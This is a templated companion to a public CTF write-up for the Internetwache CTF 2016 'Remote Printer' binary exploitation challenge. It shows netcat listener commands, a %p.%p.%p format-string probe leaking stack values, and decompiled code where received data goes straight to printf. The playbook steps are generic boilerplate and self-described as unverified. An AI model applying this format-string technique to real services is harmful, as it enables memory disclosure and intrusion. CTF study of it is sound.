# Remote Printer (exp-80)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5FA19FD685808BD5`
> Repository: ByteBandits/writeups
> Original path: internetwache-ctf-2016/exploit/remote-printer/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/internetwache-ctf-2016/exploit/remote-printer/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Internetwache CTF 2016
**Difficulty:** 

## Description

Public internetwache ctf 2016 write-up for Remote Printer (exp-80).

## Concept

Reproduce the documented solution for Remote Printer (exp-80) and recover the flag.

## Objective

Reproduce the documented solution for Remote Printer (exp-80) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/5 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, pwntools, gdb, checksec, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file RemotePrinter
RemotePrinter: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=3db29aea1dc4af0eb3f7104e529f856256a1d775, stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
nc -l -p 8000 -vv
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
./RemotePrinter
This is a remote printer!
Enter IPv4 address:127.0.0.1
Enter port:8000
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
nc -l -p 8000 -vv
listening on [any] 8000 ...
connect to [127.0.0.1] from Hack-Machine [127.0.0.1] 38908
%p.%p.%p
 sent 9, rcvd 0
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
./RemotePrinter
This is a remote printer!
Enter IPv4 address:127.0.0.1
Enter port:8000
Thank you, I'm trying to print 127.0.0.1:8000 now!
0xffc8425c.0x2000.(nil)
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```c
function sub_80486d5 {
    eax = *stdout;
    setbuf(eax, 0x0);
    puts("This is a remote printer!");
    printf("Enter IPv4 address:");
    __isoc99_scanf(0x804896e, var_18);
    printf("Enter port:");
    __isoc99_scanf(0x804897f, 0x0);
    printf("Thank you, I'm trying to print %s:%d now!\n", var_18, 0x0);
    esp = (((((((esp - 0x8 - 0x4 - 0x4) + 0x10 - 0xc - 0x4) + 0x10 - 0xc - 0x4) + 0x10 - 0x8 - 0x4 - 0x4) + 0x10 - 0xc - 0x4) + 0x10 - 0x8 - 0x4 - 0x4) + 0x10 - 0x4 - 0x4 - 0x4 - 0x4) + 0x10;
    sub_8048786(var_18, 0x0);
    return 0x0;
}
function sub_8048786 {
    esp = (esp - 0x4 - 0x4 - 0x4 - 0x4) + 0x10;
    var_C = socket(0x2, 0x1, 0x0);
    if (var_C == 0xffffffff) {
            puts("No socket :(");
    }
    else {
            inet_addr(arg0);
            htons();
            esp = (((esp - 0xc - 0x4) + 0x10 - 0xc - 0x4) + 0x10 - 0x4 - 0x4 - 0x4 - 0x4) + 0x10;
            if (connect(var_C, 0x2, 0x10) < 0x0) {
                    perror("No communication :(\n");
            }
            else {
                    esp = (esp - 0x4 - 0x4 - 0x4 - 0x4) + 0x10;
                    if (recv(var_C, var_201C, 0x2000, 0x0) < 0x0) {
                            puts("No data :(");
                    }
                    else {
                            printf(var_201C);
                            close(var_C);
                    }
            }
    }
    return;
}
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `internetwache-ctf-2016/exploit/remote-printer/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/internetwache-ctf-2016/exploit/remote-printer/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
